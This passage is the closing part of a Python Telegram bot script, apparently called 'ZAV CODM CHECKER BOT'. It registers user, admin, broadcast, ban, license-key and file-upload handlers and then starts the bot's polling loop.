    app.add_handler(CommandHandler("status", status))
    app.add_handler(CommandHandler("admin", admin))
    app.add_handler(CommandHandler("help", help_cmd))
    
    # Broadcast & Admin commands
    app.add_handler(CommandHandler("broadcast", broadcast))
    app.add_handler(CommandHandler("broadcast_pin", broadcast_pin))
    app.add_handler(CommandHandler("userlist", userlist))
    app.add_handler(CommandHandler("ban", ban_user))
    app.add_handler(CommandHandler("unban", unban_user))
    app.add_handler(CommandHandler("genkey", genkey))
    app.add_handler(CommandHandler("keyslist", keyslist))
    app.add_handler(CommandHandler("deactivate", deactivate))
    
    # File handler
    app.add_handler(MessageHandler(filters.Document.ALL, handle_file))
    
    # Button handler
    app.add_handler(CallbackQueryHandler(button_handler))
    
    print("🤖 ZAV CODM CHECKER BOT with BROADCAST STARTED!")
    app.run_polling()

if __name__ == "__main__":
    main()